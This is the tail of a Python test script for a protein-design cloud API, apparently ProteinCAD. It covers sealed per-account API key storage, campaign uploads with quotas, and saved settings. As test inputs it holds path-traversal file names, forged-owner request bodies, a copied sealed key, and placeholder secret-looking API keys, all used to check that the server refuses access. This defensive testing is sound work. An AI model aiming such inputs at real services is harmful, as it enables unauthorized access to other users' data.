          status["state"] == "image_cannot", str(status))
    world.model_is("ligandmpnn", "failed", instance_id="i-1", error="hash mismatch")
    models, status = view_of(image_tools=IMAGE_OK, published="ligandmpnn")
    check("a download that failed says how, in the model's own words",
          status["state"] == "failed" and "hash mismatch" in status["why"], str(status))
    world.model_is("ligandmpnn", "downloading", instance_id="i-1")
    models, status = view_of(image_tools=IMAGE_OK, published="ligandmpnn")
    check("and one under way is `fetching`", status["state"] == "fetching", str(status))

with World() as world:
    view = world.call("GET", "/machine", function="api")["json"]
    check("with no machine up nothing can be said, and the reply says that instead",
          view["ligandmpnn_status"]["state"] == "unknown"
          and "no machine is up" in view["ligandmpnn_status"]["why"],
          str(view["ligandmpnn_status"]))
    check("  for every model, not only LigandMPNN",
          all(m["availability"] == "unknown" for m in view["models"]))


# ================================================ keys kept for an account

section("an API key kept for the account that is signed in")

ACCOUNT = {"PROTEINCAD_ACCOUNT_TABLE": "proteincad-accounts",
           "PROTEINCAD_ACCOUNT_KEY": "alias/proteincad-accounts"}
SECRET = "sk-proj-Zq8vLm3xT7rYw2nKd9bHc4fAeP6uJs1G"
SECRET_ANT = "sk-ant-api03-Qw7eRt5yUi3oPl1kJh9gFd2sAz8xCv4b"


def leaks(world, answer, *needles):
    """Where a key could have ended up other than the one place it belongs."""
    everywhere = {
        "the response": answer["body"],
        "the table": repr(world.dynamo.items),
        "the bucket": repr(world.s3.objects),
        "the queue": repr(world.sqs.messages),
    }
    return [where for where, text in everywhere.items()
            if any(needle in text for needle in needles)]


with World() as world:
    gone = world.call("GET", "/account/keys", function="api")
    check("a deployment with nowhere to keep them says so, plainly",
          gone["statusCode"] == 501 and "does not keep" in gone["json"]["error"])
    saved = world.call("POST", "/account/keys/openai",
                       {"key": SECRET}, function="api")
    check("and does not pretend to have kept one", saved["statusCode"] == 501
          and not world.dynamo.items)

with World(**ACCOUNT) as world:
    first = world.call("POST", "/account/keys/openai",
                       {"key": SECRET}, function="api")
    check("a key is kept", first["statusCode"] == 200
          and first["json"]["provider"] == "openai", str(first["json"]))
    check("the answer does not hand the key back", SECRET not in first["body"])

    row = world.dynamo.items.get(("ACCOUNT#user-one", "KEY#openai"))
    check("it is stored under the account's own subject", row is not None)
    check("what is stored is sealed, not the key",
          row is not None and SECRET not in json.dumps(row)
          and cloud_api.item_to_dict(row).get("sealed"))
    fields = set(row or {})
    check("the row carries no `user_id`, so it can never appear in a job listing",
          "user_id" not in fields and not cloud_api.user_jobs("user-one"))
    check("and no `expires`, because a key is not meant to vanish after a month",
          "expires" not in fields)
    check("and it went to the accounts table, not the jobs table",
          all(table == "proteincad-accounts" for call, table in world.dynamo.calls
              if call == "put_item"))
    check("sealed against the owner and the provider, so it opens for nobody else",
          ("encrypt", "alias/proteincad-accounts",
           {"owner": "user-one", "provider": "openai"}) in world.kms.calls)
    check("it is in none of the places a secret leaks to: the reply, the table, "
          "the bucket, the queue", leaks(world, first, SECRET) == [],
          str(leaks(world, first, SECRET)))

    back = world.call("GET", "/account/keys", function="api")
    check("the same account reads it back, on another laptop",
          back["json"]["keys"]["openai"]["key"] == SECRET, str(back["json"])[:120])
    check("and is told it was saved, and when",
          back["json"]["keys"]["openai"]["saved"] > 0)
    check("with nothing for the provider it never gave",
          "anthropic" not in back["json"]["keys"])

    other = world.call("GET", "/account/keys", user="user-two", function="api")
    check("somebody else on the same deployment is shown nothing",
          other["statusCode"] == 200 and other["json"]["keys"] == {}
          and SECRET not in other["body"])
    check("there is no way to ask for somebody else's: the owner is not a field",
          world.call("GET", "/account/keys", user="user-two", function="api",
                     query={"owner": "user-one", "user_id": "user-one"}
                     )["json"]["keys"] == {})
    forged = world.call("POST", "/account/keys/openai",
                        {"key": "sk-proj-attacker-0000000000000000",
                         "owner": "user-one", "user_id": "user-one"},
                        user="user-two", function="api")
    check("a body naming another owner is ignored, not obeyed",
          forged["statusCode"] == 200
          and world.call("GET", "/account/keys", function="api"
                         )["json"]["keys"]["openai"]["key"] == SECRET
          and world.call("GET", "/account/keys", user="user-two", function="api"
                         )["json"]["keys"]["openai"]["key"] == "sk-proj-attacker-0000000000000000")
    world.dynamo.items.pop(("ACCOUNT#user-two", "KEY#openai"))

    # A sealed value lifted out of one row and put in another.
    world.dynamo.items[("ACCOUNT#user-two", "KEY#openai")] = dict(row)
    stolen = world.call("GET", "/account/keys", user="user-two", function="api")
    check("a sealed key copied into somebody else's row does not open",
          stolen["json"]["keys"] == {} and "openai" in stolen["json"].get("problems", {})
          and SECRET not in stolen["body"], str(stolen["json"])[:160])
    world.dynamo.items[("ACCOUNT#user-two", "KEY#anthropic")] = dict(row)
    moved = world.call("GET", "/account/keys", user="user-two", function="api")
    check("nor into another provider's slot",
          "anthropic" not in moved["json"]["keys"])
    world.dynamo.items.pop(("ACCOUNT#user-two", "KEY#openai"))
    world.dynamo.items.pop(("ACCOUNT#user-two", "KEY#anthropic"))

    world.call("POST", "/account/keys/anthropic", {"key": SECRET_ANT},
               function="api")
    both = world.call("GET", "/account/keys", function="api")["json"]["keys"]
    check("both providers are kept side by side",
          both["openai"]["key"] == SECRET and both["anthropic"]["key"] == SECRET_ANT)

    world.call("POST", "/account/keys/openai",
               {"key": SECRET + "2"}, function="api")
    check("saving again replaces rather than adds",
          world.call("GET", "/account/keys", function="api"
                     )["json"]["keys"]["openai"]["key"] == SECRET + "2")

    gone = world.call("POST", "/account/keys/openai/delete", function="api")
    check("a key can be forgotten", gone["statusCode"] == 200
          and "openai" not in world.call("GET", "/account/keys", function="api"
                                         )["json"]["keys"])
    check("and the other provider's is untouched",
          "anthropic" in world.call("GET", "/account/keys", function="api"
                                    )["json"]["keys"])
    check("forgetting what is not there is not an error",
          world.call("POST", "/account/keys/openai/delete",
                     function="api")["statusCode"] == 200)
    check("one person's forget does not reach another's",
          (lambda: (world.call("POST", "/account/keys/anthropic/delete",
                               user="user-two", function="api"),
                    "anthropic" in world.call("GET", "/account/keys", function="api"
                                              )["json"]["keys"])[1])())

    # What a bad request is told, and that none of it repeats the key.
    refusals = {
        "an Anthropic key under OpenAI": ("openai", SECRET_ANT),
        "a key with a space in it": ("openai", "sk-abc def"),
        "a key with a newline": ("openai", "sk-abc\ndef"),
        "an OpenAI key under Anthropic": ("anthropic", SECRET),
        "no key": ("openai", ""),
        "a key far too long": ("openai", "sk-" + "a" * 500),
        "a provider that is not one": ("mistral", "sk-whatever-1234"),
        "a number for a key": ("openai", 12345),
    }
    for what, (provider, key) in refusals.items():
        answer = world.call("POST", f"/account/keys/{provider}",
                            {"key": key}, function="api")
        said = answer["body"]
        check(f"{what} is refused", answer["statusCode"] == 400, said[:80])
        check(f"  and the refusal does not repeat it",
              not (isinstance(key, str) and len(key) > 6 and key[:12] in said), said[:80])
    check("a provider in the path that is not one is refused too",
          world.call("POST", "/account/keys/mistral/delete",
                     function="api")["statusCode"] == 400)

    check("no sign-in, no keys",
          world.call("GET", "/account/keys", user=None, function="api")["statusCode"] == 401
          and world.call("POST", "/account/keys/openai", {"key": SECRET},
                         user=None, function="api")["statusCode"] == 401)

    # The function that takes the money is not the one that holds the keys.
    check("the submit function does not serve these routes",
          world.call("GET", "/account/keys", function="submit")["statusCode"] == 404)

    # When AWS misbehaves, the error must not carry the key.
    real = world.kms.encrypt

    def broken(**kwargs):
        raise Boom("KMSInternalException")
    world.kms.encrypt = broken
    failed_save = world.call("POST", "/account/keys/openai",
                             {"key": SECRET}, function="api")
    world.kms.encrypt = real
    check("a KMS failure is a 500 that does not mention the key",
          failed_save["statusCode"] == 500 and SECRET not in failed_save["body"],
          failed_save["body"][:100])
    check("and writes nothing half-sealed",
          ("ACCOUNT#user-one", "KEY#openai") not in world.dynamo.items)

with World(**ACCOUNT) as world:
    # The role check, the way the stack renders it: only `api` may open a key.
    os.environ["PROTEINCAD_FUNCTION"] = "api"
    sealed = world.kms.encrypt(KeyId="alias/proteincad-accounts", Plaintext=b"x",
                               EncryptionContext={"owner": "u"})["CiphertextBlob"]
    for function in ("submit",):
        os.environ["PROTEINCAD_FUNCTION"] = function
        try:
            world.kms.decrypt(CiphertextBlob=sealed, KeyId="alias/proteincad-accounts",
                              EncryptionContext={"owner": "u"})
            opened = True
        except Exception:
            opened = False
        check(f"the {function} function cannot open a sealed key", not opened)
    try:
        os.environ["PROTEINCAD_FUNCTION"] = function
        world.kms.encrypt(KeyId="alias/proteincad-accounts", Plaintext=b"x",
                          EncryptionContext={"owner": "u"})
        sealed_by_it = True
    except Exception:
        sealed_by_it = False
    check(f"nor seal one", not sealed_by_it)
    os.environ["PROTEINCAD_FUNCTION"] = "api"
    check("the api function can", world.kms.decrypt(
        CiphertextBlob=sealed, KeyId="alias/proteincad-accounts",
        EncryptionContext={"owner": "u"})["Plaintext"] == b"x")



# ========================================== campaigns kept for an account

section("campaigns kept with the account")

CID = "0123456789abcdef"
CID2 = "fedcba9876543210"


def keep_campaign(world, objects, user="user-one", campaign=CID, commit=None, **extra):
    """What the browser does: ask for tickets, post each object, then commit.

    `objects` is {name: bytes}. Returns (tickets answer, commit answer).
    """
    ticket = world.call("POST", f"/account/campaigns/{campaign}/tickets",
                        {"objects": [{"name": name, "bytes": len(body)}
                                     for name, body in objects.items()]},
                        user=user, function="api", **extra)
    if ticket["statusCode"] != 200:
        return ticket, None
    for post in ticket["json"]["posts"]:
        world.s3.upload(post, objects[post["name"]])
    done = world.call("POST", f"/account/campaigns/{campaign}/commit",
                      commit or {"title": "a ring", "goal": "make a ring", "status": "idle",
                                 "created": 1.0, "updated": 2.0, "rev": 3, "writer": "tab-a"},
                      user=user, function="api", **extra)
    return ticket, done


BODY = {
    "state.json": b'{"id": "0123456789abcdef", "goal": "make a ring"}',
    "events/000000001-000000003.json": b'[{"seq": 1}, {"seq": 2}, {"seq": 3}]',
    "files/1crn.pdb": b"ATOM  " * 400,
    "artifacts/ring.pdb": b"ATOM  " * 100,
    "thread.json": b'{"messages": []}',
}

with World() as world:
    check("a deployment with nowhere to keep campaigns says so",
          world.call("GET", "/account/campaigns", function="api")["statusCode"] == 501)

with World(**ACCOUNT) as world:
    for said, kept in (({"turns": 3}, '{"turns":3}'), ({"x": "y" * 2000}, None)):
        keep_campaign(world, {"state.json": b"{}"}, commit={"rev": 1, "outcome": said})
        found = [item for key, item in world.dynamo.items.items() if key[1] == "CAMPAIGN#" + CID]
        check("an outcome is kept on the index row only when it is small",
              (found[0].get("outcome") or {}).get("S") == kept)

with World(**ACCOUNT) as world:
    ticket, done = keep_campaign(world, BODY)
    check("a campaign is kept: tickets, uploads, commit", done["statusCode"] == 200,
          str(done and done["json"])[:120])
    check("the bytes recorded are what is in the bucket",
          done["json"]["bytes"] == sum(len(body) for body in BODY.values()))
    listing = world.call("GET", "/account/campaigns", function="api")["json"]
    row = listing["campaigns"][0]
    check("it is listed, with what the panel needs to draw a row",
          row["id"] == CID and row["title"] == "a ring" and row["status"] == "idle"
          and row["rev"] == 3 and row["writer"] == "tab-a")
    check("and usage says how much is used, and of how much",
          listing["usage"]["bytes"] == done["json"]["bytes"]
          and listing["usage"]["limit"] == 5120 * 1024 * 1024)
    check("everything went under this account and this campaign",
          all(key.startswith(f"accounts/user-one/campaigns/{CID}/")
              for (_, key) in world.s3.objects))

    manifest = world.call("GET", f"/account/campaigns/{CID}", function="api")["json"]
    check("a campaign is read back as a manifest with a link for each object",
          sorted(item["name"] for item in manifest["objects"]) == sorted(BODY)
          and all(item["url"].startswith("https://") for item in manifest["objects"]))
    check("and the sizes are the stored ones",
          {item["name"]: item["bytes"] for item in manifest["objects"]}
          == {name: len(body) for name, body in BODY.items()})

    # Whose is whose.
    other = world.call("GET", "/account/campaigns", user="user-two", function="api")["json"]
    check("somebody else on the deployment sees no campaigns", other["campaigns"] == [])
    check("and cannot read this one by naming its id",
          world.call("GET", f"/account/campaigns/{CID}", user="user-two",
                     function="api")["statusCode"] == 404)
    mine, theirs = keep_campaign(world, {"state.json": b"{}"}, user="user-two")
    check("the same id for another person is a different place",
          theirs["statusCode"] == 200 and any(
              key == f"accounts/user-two/campaigns/{CID}/state.json"
              for (_, key) in world.s3.objects)
          and world.s3.objects[("proteincad-data",
                                f"accounts/user-one/campaigns/{CID}/state.json")] == BODY["state.json"])
    check("and the first person's copy is untouched",
          len(world.call("GET", f"/account/campaigns/{CID}", function="api"
                         )["json"]["objects"]) == len(BODY))
    check("nothing in a body, path or query can name an owner: the key shows only the token's",
          all(post["fields"]["key"].startswith("accounts/user-two/")
              for post in world.call(
                  "POST", f"/account/campaigns/{CID}/tickets",
                  {"objects": [{"name": "state.json", "bytes": 2}], "owner": "user-one",
                   "user_id": "user-one"}, user="user-two", function="api"
              )["json"]["posts"]))

    # Names.
    for name in ["../state.json", "files/../../x", "files/.hidden", "files/a/b",
                 "events/1-2.json", "state.json/../x", "other.txt", "", "files/",
                 "files/" + "a" * 121, "accounts/user-two/state.json", "/state.json",
                 "FILES/a.pdb", "files/a b.pdb", "files/é.pdb"]:
        answer = world.call("POST", f"/account/campaigns/{CID}/tickets",
                            {"objects": [{"name": name, "bytes": 1}]}, function="api")
        check(f"a campaign may not keep a thing called {name[:30]!r}",
              answer["statusCode"] == 400, str(answer["json"])[:70])
    ok = world.call("POST", f"/account/campaigns/{CID}/tickets",
                    {"objects": [{"name": "files/a.b-c_d.pdb", "bytes": 1},
                                 {"name": "files/_scene-1.pdb", "bytes": 1},
                                 {"name": "artifacts/R1.cif", "bytes": 1}]}, function="api")
    check("and the names the workspace really makes are accepted",
          ok["statusCode"] == 200 and len(ok["json"]["posts"]) == 3)
    for campaign in ["../x", "0123456789ABCDEF", "0123456789abcde", "0123456789abcdef0", "nope"]:
        answer = world.call("POST", f"/account/campaigns/{campaign}/tickets",
                            {"objects": [{"name": "state.json", "bytes": 1}]}, function="api")
        check(f"{campaign!r} is not a campaign id", answer["statusCode"] in (400, 404))

    # Sizes.
    big = world.call("POST", f"/account/campaigns/{CID}/tickets",
                     {"objects": [{"name": "files/big.pdb", "bytes": 26 * 1024 * 1024}]},
                     function="api")
    check("one object may not be over 25 MB", big["statusCode"] == 413, str(big["json"])[:70])
    for bad in (-1, 1.5, "9", True, None):
        answer = world.call("POST", f"/account/campaigns/{CID}/tickets",
                            {"objects": [{"name": "state.json", "bytes": bad}]}, function="api")
        check(f"a size of {bad!r} is refused", answer["statusCode"] == 400)
    check("a hundred and one objects at once is refused",
          world.call("POST", f"/account/campaigns/{CID}/tickets",
                     {"objects": [{"name": f"files/f{i}.pdb", "bytes": 1} for i in range(101)]},
                     function="api")["statusCode"] == 400)
    for body in ([], "x", 3, None):
        answer = world.call("POST", f"/account/campaigns/{CID}/tickets", body, function="api")
        check(f"a body that is {type(body).__name__} is a 400, not a crash",
              answer["statusCode"] == 400, str(answer["json"])[:60])
    answer = world.call("POST", "/account/keys/openai", [], function="api")
    check("the same for the key route", answer["statusCode"] == 400)

    small = world.call("POST", f"/account/campaigns/{CID2}/tickets",
                       {"objects": [{"name": "files/x.pdb", "bytes": 10}]}, function="api")
    post = small["json"]["posts"][0]
    check("a ticket carries the size it was asked for as a ceiling", world.s3.ceiling(post) == 10)
    try:
        world.s3.upload(post, b"x" * 11)
        refused = False
    except Boom:
        refused = True
    check("so an object larger than declared is refused by S3", refused)

    # What is committed is what is there.
    world.s3.objects[("proteincad-data", f"accounts/user-one/campaigns/{CID2}/state.json")] = b"{}"
    lied = world.call("POST", f"/account/campaigns/{CID2}/commit",
                      {"title": "t" * 5000, "goal": "g" * 5000, "bytes": 1, "status": "s" * 90,
                       "rev": "not a number", "updated": "later"}, function="api")
    check("commit takes the size from the bucket, not from the caller",
          lied["json"]["bytes"] == 2, str(lied["json"])[:80])
    row2 = [r for r in world.call("GET", "/account/campaigns", function="api"
                                  )["json"]["campaigns"] if r["id"] == CID2][0]
    check("and keeps fields to a sane length, and numbers as numbers",
          len(row2["title"]) == 120 and len(row2["goal"]) == 300 and len(row2["status"]) == 24
          and row2["rev"] == 0 and row2["updated"] == 0)
    check("a campaign with no state.json cannot be committed",
          world.call("POST", f"/account/campaigns/{'a' * 16}/commit", {},
                     function="api")["statusCode"] == 400)

    # Deleting.
    before = len(world.s3.objects)
    gone = world.call("POST", f"/account/campaigns/{CID}/delete", function="api")
    check("a campaign can be deleted, objects and index row",
          gone["json"]["objects"] == len(BODY)
          and not any(f"/campaigns/{CID}/" in key and "user-one" in key
                      for (_, key) in world.s3.objects)
          and all(r["id"] != CID for r in world.call("GET", "/account/campaigns",
                                                     function="api")["json"]["campaigns"]))
    check("without touching anybody else's, or the same id under another account",
          any(key == f"accounts/user-two/campaigns/{CID}/state.json"
              for (_, key) in world.s3.objects)
          and len(world.s3.objects) == before - len(BODY))
    check("deleting what is not there is not an error",
          world.call("POST", f"/account/campaigns/{CID}/delete", function="api"
                     )["statusCode"] == 200)

    check("the submit function does not serve these",
          world.call("GET", "/account/campaigns", function="submit")["statusCode"] == 404)
    check("no sign-in, no campaigns",
          world.call("GET", "/account/campaigns", user=None, function="api")["statusCode"] == 401)

with World(**ACCOUNT) as world:
    # Pages. The fake lists two at a time, so five objects need three requests.
    world.s3.page_size = 2
    keep_campaign(world, BODY)
    manifest = world.call("GET", f"/account/campaigns/{CID}", function="api")["json"]
    check("a listing longer than a page is read to the end",
          len(manifest["objects"]) == 5, str(len(manifest["objects"])))
    was = cloud_api.CAMPAIGN_OBJECTS
    cloud_api.CAMPAIGN_OBJECTS = 3
    try:
        crowded = world.call("GET", f"/account/campaigns/{CID}", function="api")
    finally:
        cloud_api.CAMPAIGN_OBJECTS = was
    check("and a campaign with an absurd number of objects is refused", crowded["statusCode"] == 413)

with World(**ACCOUNT, PROTEINCAD_ACCOUNT_MB="1") as world:
    first = keep_campaign(world, {"state.json": b"{}", "files/a.pdb": b"x" * 600_000})[1]
    check("under the limit, a campaign is kept", first["statusCode"] == 200)
    over = world.call("POST", f"/account/campaigns/{CID2}/tickets",
                      {"objects": [{"name": "files/b.pdb", "bytes": 600_000}]}, function="api")
    check("a request that would take the account over its limit is refused",
          over["statusCode"] == 413 and "Delete campaigns" in over["json"]["error"],
          over["json"].get("error", "")[:80])
    check("and says nothing was saved", "nothing was saved" in over["json"]["error"])
    check("while a small one still fits",
          world.call("POST", f"/account/campaigns/{CID2}/tickets",
                     {"objects": [{"name": "state.json", "bytes": 100}]},
                     function="api")["statusCode"] == 200)
    world.call("POST", f"/account/campaigns/{CID}/delete", function="api")
    check("and deleting makes room again",
          world.call("POST", f"/account/campaigns/{CID2}/tickets",
                     {"objects": [{"name": "files/b.pdb", "bytes": 600_000}]},
                     function="api")["statusCode"] == 200)

with World(**ACCOUNT, PROTEINCAD_OWNERS="boss@example.com", PROTEINCAD_GUEST_ACCOUNT_MB="1") as world:
    guest = world.call("GET", "/account/campaigns", email="guest@example.com", function="api")
    owner = world.call("GET", "/account/campaigns", email="boss@example.com", function="api")
    check("a guest has a smaller allowance than an owner, as for jobs",
          guest["json"]["usage"]["limit"] == 1024 * 1024
          and owner["json"]["usage"]["limit"] == 5120 * 1024 * 1024)

with World(**ACCOUNT) as world:
    was = cloud_api.CAMPAIGNS_PER_ACCOUNT
    cloud_api.CAMPAIGNS_PER_ACCOUNT = 2
    try:
        keep_campaign(world, {"state.json": b"{}"}, campaign="1" * 16)
        keep_campaign(world, {"state.json": b"{}"}, campaign="2" * 16)
        third = world.call("POST", f"/account/campaigns/{'3' * 16}/tickets",
                           {"objects": [{"name": "state.json", "bytes": 2}]}, function="api")
        again = world.call("POST", f"/account/campaigns/{'1' * 16}/tickets",
                           {"objects": [{"name": "state.json", "bytes": 2}]}, function="api")
    finally:
        cloud_api.CAMPAIGNS_PER_ACCOUNT = was
    check("an account may keep only so many campaigns", third["statusCode"] == 413)
    check("but one it already has can still be updated", again["statusCode"] == 200)

section("settings kept with the account")

with World(**ACCOUNT) as world:
    check("nothing yet", world.call("GET", "/account/prefs", function="api")["json"]
          == {"values": {}, "updated": 0})
    saved = world.call("POST", "/account/prefs/save", {"values": {
        "proteincad.theme": "light", "proteincad.agent.model": "claude-opus-5-5",
        "proteincad.agent.effort": "high", "proteincad.bob.open": "1",
        "proteincad.agent.lastModel.openai": "gpt-5.1"}}, function="api")
    check("settings are kept", saved["statusCode"] == 200)
    back = world.call("GET", "/account/prefs", function="api")["json"]
    check("and come back as they went", back["values"]["proteincad.theme"] == "light"
          and back["values"]["proteincad.agent.lastModel.openai"] == "gpt-5.1"
          and back["updated"] > 0)
    check("somebody else has their own",
          world.call("GET", "/account/prefs", user="user-two", function="api")["json"]["values"] == {})
    for name in ["proteincad.agent.key.openai", "proteincad.agent.key.where", "proteincad.session",
                 "anything.else", "proteincad.agent.lastModel", "proteincad.agent.keyx"]:
        answer = world.call("POST", "/account/prefs/save", {"values": {name: "sk-secret-value"}},
                            function="api")
        check(f"{name} is not a setting that is kept", answer["statusCode"] == 400
              and "sk-secret-value" not in answer["body"])
    check("so a key cannot be smuggled in through settings",
          "sk-secret-value" not in repr(world.dynamo.items))
    for bad in ({"proteincad.theme": "x" * 201}, {"proteincad.theme": 5},
                {f"proteincad.agent.lastModel.p{i}": "m" for i in range(41)}, ["a"], "a"):
        check("a value that is too long, not text, too many, or not an object is refused",
              world.call("POST", "/account/prefs/save", {"values": bad},
                         function="api")["statusCode"] == 400)
    world.call("POST", "/account/prefs/save", {"values": {"proteincad.theme": "dark"}},
               function="api")
    check("saving again replaces the whole set, so removing one is saving without it",
          world.call("GET", "/account/prefs", function="api")["json"]["values"]
          == {"proteincad.theme": "dark"})
    check("the submit function does not serve them",
          world.call("GET", "/account/prefs", function="submit")["statusCode"] == 404)


print(f"\n{passed} passed, {failed} failed")
sys.exit(1 if failed else 0)
